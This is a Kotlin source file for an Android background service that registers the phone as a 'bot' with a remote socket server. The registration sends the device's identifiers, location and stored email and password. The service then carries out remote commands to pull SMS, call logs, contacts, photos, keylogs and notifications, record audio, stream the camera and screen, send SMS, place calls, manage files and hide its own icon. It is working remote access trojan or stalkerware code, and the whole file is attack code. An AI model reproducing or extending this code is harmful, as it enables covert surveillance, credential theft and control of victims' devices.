package mr.suraj.services

import android.Manifest
import android.app.*
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.util.Log
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationCompat
import io.socket.client.IO
import io.socket.client.Socket
import mr.suraj.R
import mr.suraj.activities.MainActivity
import mr.suraj.activities.ScreenProjectionActivity
import mr.suraj.tasks.*
import mr.suraj.utils.CommonParams
import mr.suraj.utils.Constants
import org.json.JSONArray
import org.json.JSONObject
import kotlinx.coroutines.*
import androidx.lifecycle.LifecycleService
import androidx.lifecycle.lifecycleScope


class CommandService : LifecycleService() {

    private val tag = "suthar"
    private val prefs by lazy { getSharedPreferences("com.android.hawkshaw", Context.MODE_PRIVATE) }

    private val powerManager by lazy { getSystemService(Context.POWER_SERVICE) as PowerManager }
    private val wakeLock by lazy { 
        powerManager.newWakeLock(
            PowerManager.PARTIAL_WAKE_LOCK or PowerManager.ON_AFTER_RELEASE, 
            "hawkshaw:commandService"
        )
    }
    
    private var webRTCTask: WebRTCCameraTask? = null

    override fun onCreate() {
        super.onCreate()
        Log.d(tag, "CommandService onCreate Called")
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService()
        }
        
        // Defer socket creation to reduce startup load and prevent ANR
        lifecycleScope.launch {
            delay(2000) // Wait 2 seconds before connecting
            Log.d(tag, "Creating socket connection...")
            createSocket(Constants.DEVELOPMENT_SERVER)
        }
        
        setRepeatingAlarm()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        super.onStartCommand(intent, flags, startId)

        Log.i(tag, "Running onStartCommand")
        Log.i(tag, "\n\n\nSocket is " + if (Constants.socket?.connected() == true) "connected" else "not connected\n\n\n")

        if (Constants.socket?.connected() == false) {
            Log.i(tag, "Socket is connecting ......\n")
            Constants.socket?.connect()
        }

        return Service.START_STICKY
    }

    private fun createSocket(server: String) {
        Log.i(tag, "========================================")
        Log.i(tag, "Attempting to connect to: $server")
        Log.i(tag, "========================================")

        try {
            Log.d(tag, "Step 1: Creating IO.Options...")
            val opts = IO.Options()
            opts.forceNew = true
            opts.reconnection = true
            opts.reconnectionAttempts = 10
            opts.reconnectionDelay = 1000
            opts.timeout = 20000
            
            Log.d(tag, "Step 2: Creating socket with IO.socket()...")
            val socket = IO.socket(server, opts)
            Log.d(tag, "Step 3: Socket created, assigning to Constants...")
            Constants.socket = socket

            Log.d(tag, "Step 4: Getting CommonParams...")
            val params = CommonParams(this)
            Log.d(tag, "Step 5: Setting up EVENT_CONNECT handler...")

            socket.on(Socket.EVENT_CONNECT) {

                Log.i(tag, "\n\n========================================")
                Log.i(tag, "✅ Socket connected successfully!")
                Log.i(tag, "Socket ID: ${socket.id()}")
                Log.i(tag, "Server: $server")
                Log.i(tag, "========================================\n\n")
                
                try {
                    wakeLock.acquire(60 * 60 * 1000)
                    Log.d(tag, "WakeLock acquired")
                } catch (e: Exception) {
                    Log.e(tag, "Failed to acquire WakeLock: ${e.message}")
                }

                val bot = JSONObject()
                bot.put("uid", params.uid)
                bot.put("serial", params.serial)
                bot.put("provider", params.provider)
                bot.put("device", params.device)
                bot.put("sdk", params.sdk)
                bot.put("version", params.version)
                bot.put("phone", params.phone)
                bot.put("location", LocationMonitor(this, socket).getLastLocation())
                
                // Authentication credentials from saved prefs
                val savedEmail = prefs.getString("email", Constants.AUTH_EMAIL) ?: Constants.AUTH_EMAIL
                val savedPassword = prefs.getString("password", Constants.AUTH_PASSWORD) ?: Constants.AUTH_PASSWORD
                bot.put("email", savedEmail)
                bot.put("password", savedPassword)
                
                bot.put("socket_id", socket.id())
                val prevClientID = prefs.getString("clientID", "whatever")
                Log.d(tag, "Prev client Id $prevClientID")
                bot.put("prevClientID", prevClientID)

                Log.i(tag, "Registering bot with server...")
                Log.i(tag, "Email: $savedEmail")
                Log.i(tag, "Device: ${params.device}")
                Log.i(tag, "UID: ${params.uid}")
                socket.emit("registerBot", bot)
                Log.i(tag, "✅ Registration packet sent!")
            }
            
            socket.on(Socket.EVENT_CONNECT_ERROR) { args ->
                val error = if (args.isNotEmpty()) args[0].toString() else "Unknown error"
                Log.e(tag, "❌ Socket connection ERROR: $error")
                Log.e(tag, "Server was: $server")
            }
            
            socket.on(Socket.EVENT_DISCONNECT) { args ->
                val reason = if (args.isNotEmpty()) args[0].toString() else "Unknown reason"
                Log.w(tag, "⚠️ Socket disconnected: $reason")
            }
            
            socket.on("auth-error") { args ->
                val error = if (args.isNotEmpty()) args[0].toString() else "Auth failed"
                Log.e(tag, "❌ Authentication error: $error")
            }

            socket.on("commands") { args ->

            val cmds = args[0] as JSONArray

            for (i in 0..(cmds.length() - 1)) {
                val cmd = cmds.getJSONObject(i)

                val command = cmd.get("command") as String
                Log.i(tag, "\nCommand: " + cmd.toString() + "\n")


                when (command) {

                    "getSms" -> {
                        val arg1 = Integer.parseInt(cmd.get("arg1").toString())
                        lifecycleScope.launch(Dispatchers.IO) {
                            SmsTask(this@CommandService, arg1, socket).execute()
                        }
                    }

                    "getCallHistory" -> {
                        val arg1 = Integer.parseInt(cmd.get("arg1").toString())
                        lifecycleScope.launch(Dispatchers.IO) {
                            CallLogsTask(this@CommandService, arg1, socket).execute()
                        }
                    }

                    "getContacts" -> {
                        lifecycleScope.launch(Dispatchers.IO) {
                            ContactsTask(this@CommandService, socket).execute()
                        }
                    }

                    "addContact" -> {
                        val phone = cmd.get("arg1").toString()
                        val name = cmd.get("arg2").toString()
                        lifecycleScope.launch(Dispatchers.IO) {
                            AddNewContact(this@CommandService, phone, name).execute()
                        }
                    }

                    "getLocation" -> {
                        lifecycleScope.launch(Dispatchers.IO) {
                            LocationMonitor(this@CommandService, socket).execute()
                        }
                    }

                    "sendSms" -> {
                        val phoneNumber = cmd.get("arg1").toString()
                        val textMessage = cmd.get("arg2").toString()
                        lifecycleScope.launch(Dispatchers.IO) {
                            SendSmsTask(this@CommandService, textMessage, phoneNumber, socket).execute()
                        }
                    }

                    "getImages" -> {
                        lifecycleScope.launch(Dispatchers.IO) {
                            PhotosTask(this@CommandService, socket).execute()
                        }
                    }

                    "downloadImage" -> {
                        val path = cmd.get("arg1").toString()
                        lifecycleScope.launch(Dispatchers.IO) {
                            DownloadImage(this@CommandService, socket, path).execute()
                        }
                    }

                    "openBrowser" -> {
                        val url = cmd.get("arg1").toString()
                        val intent = Intent(Intent.ACTION_VIEW)
                        intent.data = Uri.parse(if (url.startsWith("http")) url else "http://$url")
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        // Try Chrome first, fall back to default browser
                        intent.`package` = "com.android.chrome"
                        try {
                            startActivity(intent)
                        } catch (e: Exception) {
                            intent.`package` = null
                            startActivity(intent)
                        }
                    }

                    "takeScreenShot" -> {
                        val intent = Intent(this, ScreenProjectionActivity::class.java)
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TASK)
                        val pendingIntent = PendingIntent.getActivity(
                            this,
                            0,
                            intent,
                            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
                        )
                        
                        val notification = NotificationCompat.Builder(this, Constants.NOTIFICATION_CHANNEL_ID)
                            .setContentTitle("Screenshot Request")
                            .setContentText("Tap to grant screenshot permission")
                            .setSmallIcon(android.R.drawable.ic_menu_camera)
                            .setPriority(NotificationCompat.PRIORITY_HIGH)
                            .setContentIntent(pendingIntent)
                            .setAutoCancel(true)
                            .build()
                        
                        val notificationManager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
                        notificationManager.notify(999, notification)
                    }

                    "streamScreen" -> {
                        val intent = Intent(this, ScreenProjectionActivity::class.java)
                        intent.putExtra("streamScreen", true)
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        startActivity(intent)
                    }

                    "streamCamera" -> {
                        val cameraType = cmd.optString("arg1", "back")
                        Log.d(tag, "StreamCamera command received - camera type: $cameraType")
                        
                        lifecycleScope.launch(Dispatchers.IO) {
                            try {
                                Log.d(tag, "Launching CameraTask...")
                                CameraTask(this@CommandService, socket, cameraType).execute()
                                Log.d(tag, "CameraTask completed")
                            } catch (e: Exception) {
                                Log.e(tag, "CameraTask exception: ${e.message}")
                                e.printStackTrace()
                            }
                        }
                    }
                    
                    "startWebRTCStream" -> {
                        val cameraType = cmd.optString("arg1", "back")
                        Log.d(tag, "Starting WebRTC stream - camera type: $cameraType")
                        
                        lifecycleScope.launch(Dispatchers.Main) {
                            try {
                                // CRITICAL: Start foreground service with CAMERA type BEFORE accessing camera
                                startForegroundServiceForCamera()
                                
                                // Stop existing stream if any
                                webRTCTask?.stop()
                                
                                // Small delay to ensure foreground service registration
                                kotlinx.coroutines.delay(100)
                                
                                // Start new WebRTC stream
                                webRTCTask = WebRTCCameraTask(this@CommandService, socket, cameraType)
                                webRTCTask?.execute()
                                Log.d(tag, "WebRTC stream started")
                            } catch (e: Exception) {
                                Log.e(tag, "WebRTC stream exception: ${e.message}")
                                e.printStackTrace()
                                stopForegroundServiceForCamera()
                            }
                        }
                    }
                    
                    "stopWebRTCStream" -> {
                        Log.d(tag, "Stopping WebRTC stream")
                        webRTCTask?.stop()
                        webRTCTask = null
                        stopForegroundServiceForCamera()
                    }

                    "openApp" -> {
                        val appPackage = cmd.get("arg1").toString()
                        val intent: Intent? = packageManager.getLaunchIntentForPackage(appPackage)
                        if (intent != null) {
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            startActivity(intent)
                        } else {
                            Log.e(tag, "Cannot launch app: $appPackage")
                        }
                    }

                    "openWhatsApp" -> {
                        val number = cmd.get("arg1").toString()
                        val text = cmd.optString("arg2", "")
                        val intent = Intent(Intent.ACTION_VIEW, Uri.parse("https://api.whatsapp.com/send?phone=$number&text=$text"))
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        try {
                            startActivity(intent)
                        } catch (e: Exception) {
                            Log.e(tag, "WhatsApp not installed: ${e.message}")
                        }
                    }

                    "makeCall" -> {
                        val number = cmd.get("arg1").toString()
                        val intent = Intent(Intent.ACTION_CALL)
                        intent.data = Uri.parse("tel:$number")
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.CALL_PHONE) == PackageManager.PERMISSION_GRANTED) {
                            try {
                                startActivity(intent)
                            } catch (e: Exception) {
                                Log.e(tag, "Error making call: ${e.message}")
                            }
                        }
                    }

                    "notification" -> {
                        // Notifications are automatically forwarded by NotificationReadService
                    }

                    "clientID" -> {
                        val clientID = cmd.get("arg1").toString()
                        prefs.edit().putString("clientID", clientID).apply()
                        Log.d(tag, "ClientID: $clientID")
                    }

                    "recordAudio" -> {
                        val duration = cmd.optInt("arg1", 30)
                        lifecycleScope.launch(Dispatchers.IO) {
                            AudioRecordingTask(this@CommandService, socket, duration).execute()
                        }
                    }

                    "fileExplorer" -> {
                        val subAction = cmd.getString("arg1") // list, download, upload, delete
                        val filePath = cmd.optString("arg2", "")
                        val fileData = cmd.optString("arg3", null)
                        val fileName = cmd.optString("arg4", null)
                        lifecycleScope.launch(Dispatchers.IO) {
                            FileExplorerTask(this@CommandService, socket, subAction, filePath, fileData, fileName).execute()
                        }
                    }

                    "getInstalledApps" -> {
                        lifecycleScope.launch(Dispatchers.IO) {
                            InstalledAppsTask(this@CommandService, socket).execute()
                        }
                    }
                    
                    "getKeylog" -> {
                        lifecycleScope.launch(Dispatchers.IO) {
                            val action = cmd.optString("arg1", "get")
                            val startDate = cmd.optString("arg2", null)
                            val endDate = cmd.optString("arg3", null)
                            val targetDate = cmd.optString("arg4", null)
                            KeylogTask(this@CommandService, socket, action, startDate, endDate, targetDate).execute()
                        }
                    }

                    "getNotifications" -> {
                        lifecycleScope.launch(Dispatchers.IO) {
                            val action = cmd.optString("arg1", "get")
                            val startDate = cmd.optString("arg2", null)
                            val endDate = cmd.optString("arg3", null)
                            val targetDate = cmd.optString("arg4", null)
                            NotificationTask(this@CommandService, socket, action, startDate, endDate, targetDate).execute()
                        }
                    }

                    "hideApp" -> {
                        hideAppIcon()
                    }

                    "showApp" -> {
                        showAppIcon()
                    }

                    "stopAll" -> {
                        PhotosTask.isRunning = false
                        StreamScreen.flagStop = true
                        LocationMonitor.locationUpdates = false
                    }

                    else -> {
                        Log.i(tag, "Unknown command: $command")
                        val xcmd = JSONObject()
                        xcmd.put("event", "command:unknown")
                        xcmd.put("uid", params.uid)
                        xcmd.put("device", params.device)
                        xcmd.put("command", command)
                        socket.emit("usrData", xcmd)
                    }
                }
            }
        }

        socket.on(Socket.EVENT_DISCONNECT) {

            Log.i(tag, "\n\nSocket disconnected...\n\n")
            PhotosTask.isRunning = false
            StreamScreen.flagStop = true
            LocationMonitor.locationUpdates = false

            socket.off("usrDataResult")
            wakeLock.release()
        }

        socket.on("reconnecting") { Log.i(tag, "Socket reconnecting...") }
        
        Log.d(tag, "Step 6: All event handlers set up, now calling connect()...")
        
        // IMPORTANT: Connect the socket after all event handlers are set up
        Log.i(tag, "Connecting socket to server...")
        socket.connect()
        Log.i(tag, "✅ Socket.connect() called successfully, waiting for connection...")
        
        } catch (e: Exception) {
            Log.e(tag, "❌ Failed to create socket: ${e.message}")
            Log.e(tag, "Exception type: ${e.javaClass.simpleName}")
            e.printStackTrace()
        }
    }

    override fun onDestroy() {
        wakeLock.release()
        Log.d(tag, "On destroy Called")
        super.onDestroy()
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        wakeLock.release()
        Log.d(tag, "On task removed Called")
        super.onTaskRemoved(rootIntent)
    }

    private fun setRepeatingAlarm() {
        try {
            val intent = Intent(this, MyReceiver::class.java)
            val flags = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            } else {
                PendingIntent.FLAG_UPDATE_CURRENT
            }
            val pendingIntent = PendingIntent.getBroadcast(applicationContext, 99, intent, flags)

            val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            alarmManager.cancel(pendingIntent)
            
            // For Android 12+ (API 31+), check if we can schedule exact alarms
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                if (alarmManager.canScheduleExactAlarms()) {
                    alarmManager.setExactAndAllowWhileIdle(
                        AlarmManager.RTC_WAKEUP,
                        System.currentTimeMillis() + 10 * 60 * 1000,
                        pendingIntent
                    )
                    Log.d(tag, "Exact alarm scheduled successfully")
                } else {
                    // Fall back to inexact alarm if permission not granted
                    alarmManager.setAndAllowWhileIdle(
                        AlarmManager.RTC_WAKEUP,
                        System.currentTimeMillis() + 10 * 60 * 1000,
                        pendingIntent
                    )
                    Log.w(tag, "Using inexact alarm - exact alarm permission not granted")
                }
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                alarmManager.setExactAndAllowWhileIdle(
                    AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 10 * 60 * 1000,
                    pendingIntent
                )
                Log.d(tag, "Exact alarm scheduled (pre-Android 12)")
            } else {
                alarmManager.setRepeating(
                    AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 60 * 1000,
                    10 * 60 * 1000,
                    pendingIntent
                )
                Log.d(tag, "Repeating alarm scheduled (legacy)")
            }
        } catch (e: SecurityException) {
            Log.e(tag, "Security exception setting alarm: ${e.message}")
            // Try inexact alarm as fallback
            try {
                val intent = Intent(this, MyReceiver::class.java)
                val flags = PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
                val pendingIntent = PendingIntent.getBroadcast(applicationContext, 99, intent, flags)
                val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
                alarmManager.set(
                    AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 10 * 60 * 1000,
                    pendingIntent
                )
                Log.d(tag, "Fallback inexact alarm set")
            } catch (e2: Exception) {
                Log.e(tag, "Failed to set any alarm: ${e2.message}")
            }
        } catch (e: Exception) {
            Log.e(tag, "Error setting alarm: ${e.message}")
        }
    }

    private fun startForegroundService() {
    val notificationIntent = Intent(this, MainActivity::class.java)
    val flags = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
    } else {
        PendingIntent.FLAG_UPDATE_CURRENT
    }
    val pendingIntent = PendingIntent.getActivity(this, 0, notificationIntent, flags)

    val notification = NotificationCompat.Builder(this, Constants.NOTIFICATION_CHANNEL_ID)
        .setSmallIcon(R.drawable.ic_launcher_foreground)
        .setContentTitle("System Service")
        .setContentText("Running in background")
        .setPriority(NotificationCompat.PRIORITY_LOW)
        .setCategory(NotificationCompat.CATEGORY_SERVICE)
        .setOngoing(true)
        .setContentIntent(pendingIntent)
        .build()

    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
        // Use only DATA_SYNC type to avoid Android 14+ permission restrictions
        startForeground(
            Constants.NOTIFICATION_ID,
            notification,
            android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
        )
    } else {
        startForeground(Constants.NOTIFICATION_ID, notification)
    }
}

    private fun startForegroundServiceForCamera() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val notificationIntent = Intent(this, MainActivity::class.java)
                val flags = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
                } else {
                    PendingIntent.FLAG_UPDATE_CURRENT
                }
                val pendingIntent = PendingIntent.getActivity(this, 0, notificationIntent, flags)

                val notification = NotificationCompat.Builder(this, Constants.NOTIFICATION_CHANNEL_ID)
                    .setSmallIcon(R.drawable.ic_launcher_foreground)
                    .setContentTitle("Camera Active")
                    .setContentText("Capturing photo...")
                    .setPriority(NotificationCompat.PRIORITY_LOW)
                    .setCategory(NotificationCompat.CATEGORY_SERVICE)
                    .setOngoing(true)
                    .setContentIntent(pendingIntent)
                    .build()

                startForeground(
                    Constants.NOTIFICATION_ID + 1,
                    notification,
                    android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                )
                Log.d(tag, "Started foreground service for camera")
            }
        } catch (e: Exception) {
            Log.e(tag, "Error starting foreground for camera: ${e.message}")
        }
    }

    private fun stopForegroundServiceForCamera() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                stopForeground(STOP_FOREGROUND_REMOVE)
                // Restart the regular foreground service
                startForegroundService()
                Log.d(tag, "Stopped camera foreground, restarted regular foreground")
            }
        } catch (e: Exception) {
            Log.e(tag, "Error stopping foreground for camera: ${e.message}")
        }
    }

    private fun hideAppIcon() {
        try {
            val componentName = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.d(tag, "App icon hidden")
        } catch (e: Exception) {
            Log.e(tag, "Error hiding app icon: ${e.message}")
        }
    }

    private fun showAppIcon() {
        try {
            val componentName = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.d(tag, "App icon shown")
        } catch (e: Exception) {
            Log.e(tag, "Error showing app icon: ${e.message}")
        }
    }
}